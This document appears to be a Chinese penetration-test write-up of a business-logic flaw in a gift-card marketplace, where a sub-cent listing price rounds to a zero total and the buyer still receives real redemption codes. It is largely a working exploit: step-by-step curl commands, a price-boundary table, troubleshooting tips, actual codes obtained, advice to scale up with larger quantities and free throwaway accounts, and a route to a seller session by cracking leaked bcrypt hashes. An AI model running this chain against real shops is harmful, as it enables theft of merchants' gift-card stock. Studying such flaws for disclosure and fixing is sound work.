# 卖家可写价格 + 亚分金额按 2 位取整 → 0 元成交仍发真实兑换码

## 一句话结论
平台把 `listing.price` 当作唯一价格权威；PATCH 改价时下限校验只拦 `0` / 负数（提示文案写的是 $0.01，实现与文案不一致），而结算侧把 `total` 按 2 位小数 **四舍五入（half-up）**。两者叠加后，`0 < price < 0.005` 的任何商品在下单时 total=0、钱包实扣 0，业务侧仍走完 PAID→COMPLETED→发码，卡池（vault）真实扣减并下发真实兑换码。持有 SELLER 会话者即可以 0 成本搬空自己名下全部礼品卡库存。

## 前置条件
1. 一个 `role=SELLER` 的有效会话（能 PATCH 自己名下 listing；常见路径：下单响应泄露 bcrypt → 弱口令离线破解 → NextAuth credentials 登录）
2. 一个 `role=USER` 的会话，**钱包余额 0 也可以**（这是本链的关键，不依赖余额）
3. 目标 listing 的 vault 有库存：`GET /api/listings/{id}/codes` 的 `available > 0`
4. 直连源站 `--noproxy '*'`（走代理容易把响应体形态搞乱，造成假阴性）

## 第 1 步：先探边界，别急着下单
PATCH 是**整对象覆盖**，body 必须带全字段（title/description/price/type/gameId/quantity/deliveryTime/server/region/platform/images/tags），漏字段会被清空。

| price 取值 | PATCH 结果 | 结算 total | 结论 |
|---|---|---|---|
| `0` | 400 `{"error":"Price must be between $0.01 and $100,000"}` | — | 被拦 |
| `-0.001` | 400 同上 | — | 被拦 |
| `"1e-6"`（字符串） | 400 同上 | — | 被拦 |
| `0.001` | 200，回读 0.001 | **0** | 零元 |
| `0.0001` | 200，回读 0.0001 | **0** | 零元 |
| `1e-6` | 200，回读 1e-06 | **0** | 零元 |
| `0.004` | 200 | **0** | 零元（分界） |
| `0.005` | 200 | **0.01** | 进位，证明是 round 不是 truncate |
| `0.006` | 200 | **0.01** | 同上 |

⇒ 零额区间 = `0 < price < 0.005`；结算实现判定为 `Math.round(price*100)/100`（half-up）。
⇒ 若 0.005 也结算为 0，则说明是截断（truncate），零额区间变成 `0 < price < 0.01`，同样可用。

## 第 2 步：完整复现链（curl）

```bash
T=https://<target>
# 0) 基线
curl -sk --noproxy '*' -b jar_seller.txt "$T/api/listings/<LISTING>/codes"   # {"available":50,"used":0,"total":50}
curl -sk --noproxy '*' -b jar_buyer.txt  "$T/api/users/me"                   # walletBalance

# 1) 亚分改价（12 字段整体覆盖）
curl -sk --noproxy '*' -b jar_seller.txt -X PATCH -H 'Content-Type: application/json' \
  "$T/api/listings/<LISTING>" -d '{"title":"...","description":"...","price":0.001,"type":"SERVICE","gameId":"<GID>","quantity":999,"deliveryTime":"Instant","server":null,"region":"Global","platform":"Digital (Global)","images":"[]","tags":"[]"}'
#    判据：200 + 响应 price=0.001

# 2) 回读确认落库（不要只看 PATCH 响应）
curl -sk --noproxy '*' -b jar_seller.txt "$T/api/listings/<LISTING>"        # price=0.001, status=ACTIVE

# 3) 下单（body 不传 price/total，服务端按当前价结算）
curl -sk --noproxy '*' -b jar_buyer.txt -X POST -H 'Content-Type: application/json' \
  "$T/api/orders" -d '{"items":[{"listingId":"<LISTING>","quantity":1}],"paymentMethod":"WALLET"}'
#    判据：201 + total=0 + status=COMPLETED + paymentStatus=PAID

# 4) 资金与库存双对照
curl -sk --noproxy '*' -b jar_buyer.txt  "$T/api/wallet"                     # amount=0, balanceBefore==balanceAfter
curl -sk --noproxy '*' -b jar_seller.txt "$T/api/listings/<LISTING>/codes"   # available-1 / used+1

# 5) 取码
curl -sk --noproxy '*' -b jar_buyer.txt  "$T/api/orders/<ORDER_ID>/delivery" # {"codes":["XXXXX-XXXXX-XXXXX"],"isFirstView":true}

# 6) 复原（务必做）
curl -sk --noproxy '*' -b jar_seller.txt -X PATCH ... -d '{"price":<原价>, ...}'
```

## 第 3 步：判据清单（六条全中才下结论）
1. PATCH 返回 200 且 **GET 回读** price=0.001（不是只改内存/只改响应）
2. POST /api/orders → 201，`order.total === 0`，`paymentStatus=PAID`，`status=COMPLETED`，无二次支付确认
3. `GET /api/wallet` 最新流水 `amount=0` 且 `balanceBefore === balanceAfter`
4. 卡池计数联动：`available -1`、`used +1`、`listing.sold +1`
5. `/delivery` 返回非空 `codes[]`，且**多单之间码串互不相同**（排除固定串/回显伪造）
6. `GET /api/orders/{id}` 同一响应里 `items[].price=0.001` 而 `items[].listing.price` 已是当前（复原后的）原价 → 订单无价格快照，价格权威完全落在可写字段

## 第 4 步：跨 vendor 普适性（实测）
同一流程在 3 个卡种独立成立（改价 → 下单 → 取码 → 复原）：
- `steam-wallet-10`（原价 9.79）→ 码 `WJYCD-ZHL6R-Q69AN`，vault 50/0→49/1
- `google-play-gc-5`（原价 4.89）→ 码 `JWJR-P8XX-87UF-XPN8`，vault 50/0→49/1
- `psn-gc-10`（原价 9.79）→ 码 `8DTP-2JYB-2YZS`，vault 50/0→49/1
三枚码互不相同，且与其它批次（Amazon 等）的码也不同 ⇒ 一单一码从 vault 真实出库。

## 第 5 步：零余额决定性对照（排除“靠余额结算”）
用 `walletBalance=0` 的全新账号，price=0.001 下单：
- 201 `{"total":0,"status":"COMPLETED","paymentStatus":"PAID"}`
- 钱包流水 `{"type":"PURCHASE","amount":0,"balanceBefore":0,"balanceAfter":0}`
- `/delivery` 仍返回真实码
⇒ 与余额无关，属纯零成本获卡；任何免费注册的小号都能刷。

## 第 6 步：数量侧
- `quantity=0` / `quantity=0.5` → 400 `{"error":"Invalid order items"}`（造不出零额）
- `quantity=2` → 201 且发 2 枚码、vault used +2 ⇒ 整数倍线性放大单次收益

## 失败时的常见原因
- **PATCH 400 "Price must be between $0.01 and $100,000"**：该校验真的生效了（或你传的是 0/负数/字符串）；换字段名/换端点确认是不是同一校验层
- **PATCH 200 但回读不是新价**：读的是缓存或列表接口而非详情接口；务必回读 `GET /api/listings/{id}`
- **PATCH 200 但字段被清空**：漏字段（整对象覆盖型更新）
- **下单 400 Invalid order items**：items 结构或 quantity 非法
- **total 被抬到 ≥0.01**：结算不是 half-up，或下限已修；改用 0.0001/1e-6 再试，或判定不可用
- **/delivery 空**：订单没到 COMPLETED/PAID，先看 status
- **vault 计数不动**：先怀疑是伪造回显，不要下结论
- **listing 不属于当前 SELLER**：403/404，需要卖家本人会话

## 收尾与副作用
- 测完立刻 PATCH 复原原价，并 GET 回读确认
- 注意：`vault.used` 与已发出的码**不可逆**，`sold` 计数、卖家账面收入也会变化；平台通常无删单接口
- 建议单卡只打 1 单，够证明即可

## 证伪条件
若亚分价格被 400 拒绝、或成交时 total/钱包实扣被抬到 ≥0.01、或零余额账号被 "Insufficient wallet balance" 拒绝、或 vault 计数不变 —— 任一出现则结论不成立。

## 边界（如实）
- 全站 SKU 未逐个验证，仅在 3 个 vendor（Steam/Google Play/PSN）抽样成立；但价格与结算逻辑是全局的，且 listing 的 `metadata` 中无面值字段（无“面值-售价一致性校验”的数据模型），理论上覆盖全部礼品卡 SKU
- 该链需要 SELLER 会话；若拿不到卖家权限，可找“任意商品改价 / 任意 sellerId 下单”的替代面
- 本轮全部为脚本直连回显，未采流量快照；证据以原始响应字段与落盘文件为准